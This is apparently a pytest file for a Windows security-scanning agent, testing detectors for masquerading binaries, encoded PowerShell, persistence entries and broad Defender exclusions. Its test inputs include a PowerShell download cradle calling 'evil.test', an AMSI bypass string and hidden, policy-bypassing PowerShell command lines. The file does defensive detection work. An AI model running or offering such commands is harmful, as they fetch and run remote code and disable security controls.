from __future__ import annotations

import asyncio
import time
import uuid

import pytest

from app.agents.security.agent import SecurityAgent
from app.agents.security.scanners.base import (
    has_double_extension,
    in_suspicious_directory,
    in_trusted_path,
    is_masquerading,
)
from app.agents.security.scanners.defender import DefenderScanner
from app.agents.security.scanners.persistence import PersistenceScanner
from app.agents.security.scanners.processes import ProcessScanner
from app.core.base_agent import AgentTask


# ----------------------------------------------------------------------
# Shared path heuristics
# ----------------------------------------------------------------------

@pytest.mark.parametrize(
    "path,expected",
    [
        (r"C:\Users\bob\AppData\Local\Temp\payload.exe", True),
        (r"C:\Windows\Temp\dropper.exe", True),
        (r"C:\Users\Public\tool.exe", True),
        (r"C:\Users\bob\Downloads\installer.exe", True),
        (r"C:\Windows\System32\svchost.exe", False),
        (r"C:\Program Files\App\app.exe", False),
        # Trusted vendor paths sit inside otherwise user-writable trees.
        (r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.0\MsMpEng.exe", False),
        (None, False),
        ("", False),
    ],
)
def test_in_suspicious_directory(path, expected):
    assert in_suspicious_directory(path) is expected


@pytest.mark.parametrize(
    "path,expected",
    [
        (r"C:\ProgramData\Microsoft\Windows Defender\Platform\x\MsMpEng.exe", True),
        (r"C:\Program Files\Vendor\app.exe", True),
        (r"C:\ProgramData\SomeRandomApp\payload.exe", False),
        (None, False),
    ],
)
def test_in_trusted_path(path, expected):
    assert in_trusted_path(path) is expected


@pytest.mark.parametrize(
    "name,exe,expected",
    [
        ("svchost.exe", r"C:\Windows\System32\svchost.exe", False),
        ("svchost.exe", r"C:\Users\bob\svchost.exe", True),
        ("explorer.exe", r"C:\Windows\explorer.exe", False),
        ("explorer.exe", r"C:\Windows\Temp\explorer.exe", True),
        ("lsass.exe", r"C:\Windows\System32\lsass.exe", False),
        ("notepad.exe", r"C:\Users\bob\notepad.exe", False),  # not a protected binary
        ("svchost.exe", None, False),
    ],
)
def test_is_masquerading(name, exe, expected):
    assert is_masquerading(name, exe) is expected


@pytest.mark.parametrize(
    "path,expected",
    [
        (r"C:\tmp\invoice.pdf.exe", True),
        (r"C:\tmp\photo.jpg.scr", True),
        (r"C:\tmp\report.docx.bat", True),
        (r"C:\tmp\document.pdf", False),
        (r"C:\tmp\app.exe", False),
        (r"C:\tmp\archive.tar.gz", False),
        (r"C:\tmp\my.app.exe", False),  # 'app' is not a decoy document extension
    ],
)
def test_has_double_extension(path, expected):
    assert has_double_extension(path) is expected


# ----------------------------------------------------------------------
# Process heuristics
# ----------------------------------------------------------------------

@pytest.fixture
def process_scanner() -> ProcessScanner:
    return ProcessScanner()


def _titles(findings) -> str:
    return " | ".join(f.title for f in findings)


def test_masquerading_system_binary_is_critical(process_scanner):
    findings = process_scanner._evaluate(
        pid=4242,
        name="svchost.exe",
        exe=r"C:\Users\bob\AppData\Roaming\svchost.exe",
        cmdline="svchost.exe",
        username="CORP\\bob",
        parent_name="explorer.exe",
    )
    masquerade = [f for f in findings if f.mitre_technique == "T1036.005"]
    assert masquerade, f"expected masquerading finding, got: {_titles(findings)}"
    assert masquerade[0].severity == "critical"
    assert masquerade[0].confidence_score >= 0.9


def test_legitimate_system_binary_produces_no_masquerade_finding(process_scanner):
    findings = process_scanner._evaluate(
        pid=800,
        name="svchost.exe",
        exe=r"C:\Windows\System32\svchost.exe",
        cmdline="svchost.exe -k netsvcs",
        username="NT AUTHORITY\\SYSTEM",
        parent_name="services.exe",
    )
    assert not [f for f in findings if f.mitre_technique == "T1036.005"]


# --- Regressions from a live scan that reported healthy system state as threats ---

def test_explorer_in_windows_root_is_not_masquerading(process_scanner):
    """explorer.exe lives in C:\\Windows, not System32 — every desktop session has one."""
    findings = process_scanner._evaluate(
        pid=1000,
        name="explorer.exe",
        exe=r"C:\Windows\explorer.exe",
        cmdline="C:\\Windows\\Explorer.EXE",
        username="CORP\\bob",
        parent_name="userinit.exe",
    )
    assert not [f for f in findings if f.mitre_technique == "T1036.005"], (
        "explorer.exe in its real location must not be reported as masquerading"
    )


def test_explorer_outside_windows_root_is_still_masquerading(process_scanner):
    findings = process_scanner._evaluate(
        pid=1001,
        name="explorer.exe",
        exe=r"C:\Users\bob\AppData\Local\Temp\explorer.exe",
        cmdline="explorer.exe",
        username="CORP\\bob",
        parent_name="cmd.exe",
    )
    assert [f for f in findings if f.mitre_technique == "T1036.005"]


@pytest.mark.parametrize(
    "exe",
    [
        r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26060.3008-0\MsMpEng.exe",
        r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.0\NisSrv.exe",
        r"C:\Program Files\Vendor\agent.exe",
    ],
)
def test_trusted_vendor_paths_are_not_flagged_as_suspicious_location(process_scanner, exe):
    """Defender runs from ProgramData by design; flagging it is pure noise."""
    findings = process_scanner._evaluate(
        pid=500,
        name="msmpeng.exe",
        exe=exe,
        cmdline=exe,
        username="NT AUTHORITY\\SYSTEM",
        parent_name="services.exe",
    )
    assert not [f for f in findings if "user-writable directory" in f.title]


def test_wsl_dash_e_is_not_reported_as_encoded_command(process_scanner):
    """wsl.exe -e takes a command name, not a PowerShell payload."""
    findings = process_scanner._evaluate(
        pid=600,
        name="wsl.exe",
        exe=r"C:\Program Files\WSL\wsl.exe",
        cmdline="wsl.exe -e /usr/bin/wslinfo --networking-mode",
        username="CORP\\bob",
        parent_name="explorer.exe",
    )
    assert not [f for f in findings if f.mitre_technique == "T1027"]


def test_non_powershell_host_never_reports_encoded_command(process_scanner):
    import base64

    encoded = base64.b64encode("whoami".encode("utf-16-le")).decode()
    findings = process_scanner._evaluate(
        pid=601,
        name="wsl.exe",
        exe=r"C:\Windows\System32\wsl.exe",
        cmdline=f"wsl.exe -e {encoded}",
        username="bob",
        parent_name="explorer.exe",
    )
    assert not [f for f in findings if f.mitre_technique == "T1027"]


def test_decode_rejects_non_text_base64(process_scanner):
    """Random bytes often decode as UTF-16LE control characters, not a real payload."""
    import base64

    blob = base64.b64encode(bytes(range(1, 33))).decode()
    assert process_scanner._try_decode_powershell(f"powershell -enc {blob}") is None


def test_builtin_microsoft_task_lolbin_is_not_flagged():
    """OS built-in tasks legitimately invoke rundll32."""
    command = r"rundll32.exe C:\Windows\system32\pcasvc.dll,PcaPatchSdbTask"
    assert PersistenceScanner._assess_autostart_command(command, strict=True) is None
    # The same command from a non-built-in task is still worth reporting.
    assert PersistenceScanner._assess_autostart_command(command, strict=False) is not None


def test_strict_mode_still_reports_encoded_payloads():
    """Provenance does not excuse an encoded payload."""
    command = "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"
    result = PersistenceScanner._assess_autostart_command(command, strict=True)
    assert result is not None
    assert result[0] == "critical"


def test_office_spawning_powershell_is_critical(process_scanner):
    findings = process_scanner._evaluate(
        pid=5150,
        name="powershell.exe",
        exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        cmdline="powershell.exe -nop -w hidden",
        username="CORP\\bob",
        parent_name="winword.exe",
    )
    macro = [f for f in findings if "Office application spawned" in f.title]
    assert macro, f"expected Office parent finding, got: {_titles(findings)}"
    assert macro[0].severity == "critical"
    assert macro[0].mitre_tactic == "Execution"


def test_amsi_bypass_detected(process_scanner):
    findings = process_scanner._evaluate(
        pid=1,
        name="powershell.exe",
        exe=r"C:\Windows\System32\powershell.exe",
        cmdline="powershell -c [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
        username="bob",
        parent_name="cmd.exe",
    )
    amsi = [f for f in findings if f.mitre_technique == "T1562.001"]
    assert amsi, f"expected AMSI bypass finding, got: {_titles(findings)}"
    assert amsi[0].severity == "critical"


def test_download_cradle_with_iex_is_critical(process_scanner):
    findings = process_scanner._evaluate(
        pid=2,
        name="powershell.exe",
        exe=r"C:\Windows\System32\powershell.exe",
        cmdline="powershell IEX (New-Object Net.WebClient).DownloadString('http://evil.test/a.ps1')",
        username="bob",
        parent_name="cmd.exe",
    )
    fileless = [f for f in findings if f.mitre_technique == "T1059.001"]
    assert fileless, f"expected download cradle finding, got: {_titles(findings)}"
    assert fileless[0].severity == "critical"
    assert "fileless" in fileless[0].tags


def test_hidden_window_with_policy_bypass(process_scanner):
    findings = process_scanner._evaluate(
        pid=3,
        name="powershell.exe",
        exe=r"C:\Windows\System32\powershell.exe",
        cmdline="powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File x.ps1",
        username="bob",
        parent_name="cmd.exe",
    )
    assert [f for f in findings if f.mitre_technique == "T1564.003"]


def test_benign_process_yields_no_findings(process_scanner):
    findings = process_scanner._evaluate(
        pid=1234,
        name="notepad.exe",
        exe=r"C:\Windows\System32\notepad.exe",
        cmdline=r"notepad.exe C:\Users\bob\Documents\notes.txt",
        username="CORP\\bob",
        parent_name="explorer.exe",
    )
    assert findings == []


def test_encoded_powershell_is_decoded(process_scanner):
    import base64

    payload = "Write-Host 'compromised'"
    encoded = base64.b64encode(payload.encode("utf-16-le")).decode()

    findings = process_scanner._evaluate(
        pid=99,
        name="powershell.exe",
        exe=r"C:\Windows\System32\powershell.exe",
        cmdline=f"powershell.exe -enc {encoded}",
        username="bob",
        parent_name="cmd.exe",
    )
    encoded_findings = [f for f in findings if f.mitre_technique == "T1027"]
    assert encoded_findings, f"expected encoded command finding, got: {_titles(findings)}"
    assert encoded_findings[0].raw_data["decoded_command"] == payload


def test_decode_powershell_handles_unpadded_base64(process_scanner):
    import base64

    payload = "whoami"
    encoded = base64.b64encode(payload.encode("utf-16-le")).decode().rstrip("=")
    decoded = process_scanner._try_decode_powershell(f"powershell -enc {encoded}")
    assert decoded == payload


def test_decode_powershell_returns_none_for_garbage(process_scanner):
    assert process_scanner._try_decode_powershell("powershell.exe -File script.ps1") is None


@pytest.mark.parametrize(
    "cmdline",
    [
        "powershell.exe -ExecutionPolicy Unrestricted -File C:\\scripts\\deploy.ps1",
        "powershell.exe -ExecutionPolicy RemoteSigned -File setup.ps1",
        "powershell -ExecutionPolicy Bypass -File install.ps1",
    ],
)
def test_execution_policy_is_not_mistaken_for_encoded_command(process_scanner, cmdline):
    """
    -ExecutionPolicy shares the '-e' prefix with -EncodedCommand. Its values must
    never be reported as an encoded payload.
    """
    findings = process_scanner._evaluate(
        pid=7,
        name="powershell.exe",
        exe=r"C:\Windows\System32\powershell.exe",
        cmdline=cmdline,
        username="bob",
        parent_name="explorer.exe",
    )
    assert not [f for f in findings if f.mitre_technique == "T1027"], (
        f"false positive encoded-command finding for: {cmdline}"
    )


@pytest.mark.parametrize("flag", ["-e", "-en", "-enc", "-EncodedCommand"])
def test_all_encoded_command_abbreviations_are_detected(process_scanner, flag):
    import base64

    encoded = base64.b64encode("whoami".encode("utf-16-le")).decode()
    assert process_scanner._try_decode_powershell(f"powershell {flag} {encoded}") == "whoami"


# ----------------------------------------------------------------------
# Persistence heuristics
# ----------------------------------------------------------------------

@pytest.mark.parametrize(
    "command,expected_severity",
    [
        ("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A", "critical"),
        ("powershell IEX (New-Object Net.WebClient).DownloadString('http://x/a')", "critical"),
        (r"C:\Users\bob\AppData\Roaming\updater.exe", "high"),
        (r"rundll32.exe C:\Program Files\thing.dll,Entry", "high"),
        (r"C:\Program Files\Vendor\updater.exe /silent", None),
        ("", None),
    ],
)
def test_assess_autostart_command(command, expected_severity):
    result = PersistenceScanner._assess_autostart_command(command)
    if expected_severity is None:
        assert result is None
    else:
        assert result is not None, f"expected {expected_severity} for {command!r}"
        assert result[0] == expected_severity


@pytest.mark.parametrize(
    "path,expected",
    [
        (r"C:\Program Files\My App\service.exe", True),
        (r'"C:\Program Files\My App\service.exe"', False),
        (r"C:\Windows\System32\svchost.exe -k netsvcs", False),
        (r"C:\Services\runner.exe", False),
        ("", False),
    ],
)
def test_unquoted_service_path_detection(path, expected):
    assert PersistenceScanner._has_unquoted_path_vulnerability(path) is expected


# ----------------------------------------------------------------------
# Defender exclusion analysis
# ----------------------------------------------------------------------

@pytest.mark.parametrize(
    "paths,expected_count",
    [
        ([r"C:\\"], 1),
        ([r"C:\Users"], 1),
        (["*"], 1),
        ([r"C:\Program Files\LineOfBusinessApp"], 0),
        ([r"C:\Users", r"C:\Program Files\App", "D:"], 2),
        (None, 0),
        ([], 0),
    ],
)
def test_overly_broad_exclusions(paths, expected_count):
    assert len(DefenderScanner._overly_broad_exclusions(paths)) == expected_count


def test_exclusion_accepts_bare_string():
    assert DefenderScanner._overly_broad_exclusions(r"C:\Users") == [r"C:\Users"]


# ----------------------------------------------------------------------
# Agent wiring
# ----------------------------------------------------------------------

@pytest.mark.asyncio
async def test_health_check_reports_scanner_coverage():
    agent = SecurityAgent()
    health = await agent.health_check()

    assert health["healthy"] is True
    assert health["agent_type"] == "security"
    assert health["scanners_total"] == 8
    # Cross-platform scanners must be supported regardless of host OS.
    assert "processes" in health["scanners_supported"]
    assert "ransomware" in health["scanners_supported"]


def test_scanner_selection_filters_by_name():
    agent = SecurityAgent()
    selected = agent._select_scanners(["processes", "defender"])
    assert {s.name for s in selected} == {"processes", "defender"}


def test_unknown_scanner_names_fall_back_to_all():
    agent = SecurityAgent()
    selected = agent._select_scanners(["does_not_exist"])
    assert len(selected) == 8


def test_empty_selection_runs_all_scanners():
    agent = SecurityAgent()
    assert len(agent._select_scanners(None)) == 8
    assert len(agent._select_scanners([])) == 8


@pytest.mark.asyncio
async def test_scan_does_not_block_the_event_loop():
    """
    Scanners do blocking filesystem and process I/O. If any of it runs inline
    instead of in a worker thread, the event loop stalls — which both freezes
    the API server and stops the agent's own timeout from ever firing.

    This measures whether a concurrent heartbeat keeps ticking during a scan.
    """
    agent = SecurityAgent()
    ticks = 0
    stop = asyncio.Event()

    async def heartbeat() -> None:
        nonlocal ticks
        while not stop.is_set():
            await asyncio.sleep(0.01)
            ticks += 1

    beat = asyncio.create_task(heartbeat())
    task = AgentTask(agent_type="security", payload={"scan_type": "quick"})

    started = time.monotonic()
    findings = [f async for f in agent.execute(task)]
    elapsed = time.monotonic() - started

    stop.set()
    await beat

    # A loop blocked by synchronous I/O would produce near-zero ticks
    # regardless of how long the scan took.
    expected_minimum = min(20, max(1, int(elapsed / 0.05)))
    assert ticks >= expected_minimum, (
        f"event loop appears blocked: only {ticks} heartbeat ticks during a "
        f"{elapsed:.1f}s scan producing {len(findings)} finding(s)"
    )


@pytest.mark.asyncio
async def test_scanner_timeout_is_enforced(monkeypatch):
    """A scanner that hangs must be cancelled rather than stalling the agent."""
    from app.agents.security import agent as agent_module

    monkeypatch.setattr(agent_module, "_PER_SCANNER_TIMEOUT_SECONDS", 1)
    agent = SecurityAgent()

    class HangingScanner:
        name = "hanging"
        requires_windows = False

        def is_supported(self, ctx):
            return True

        async def scan(self, ctx):
            await asyncio.sleep(30)
            yield  # pragma: no cover - never reached

    agent._scanners = [HangingScanner()]

    started = time.monotonic()
    findings = [f async for f in agent.execute(AgentTask(agent_type="security"))]
    elapsed = time.monotonic() - started

    assert findings == []
    assert elapsed < 10, f"scanner timeout did not fire; took {elapsed:.1f}s"


@pytest.mark.asyncio
async def test_scanner_failure_does_not_abort_scan(monkeypatch):
    """A failing scanner must not prevent the remaining scanners from running."""
    agent = SecurityAgent()

    class ExplodingScanner:
        name = "exploding"
        requires_windows = False

        def is_supported(self, ctx):
            return True

        async def scan(self, ctx):
            raise RuntimeError("scanner blew up")
            yield  # pragma: no cover - unreachable, makes this an async generator

    working = [s for s in agent._scanners if s.name == "processes"]
    agent._scanners = [ExplodingScanner(), *working]

    task = AgentTask(agent_type="security", payload={"scan_type": "quick"})
    # Must complete without raising despite the failing scanner.
    findings = [f async for f in agent.execute(task)]
    assert isinstance(findings, list)
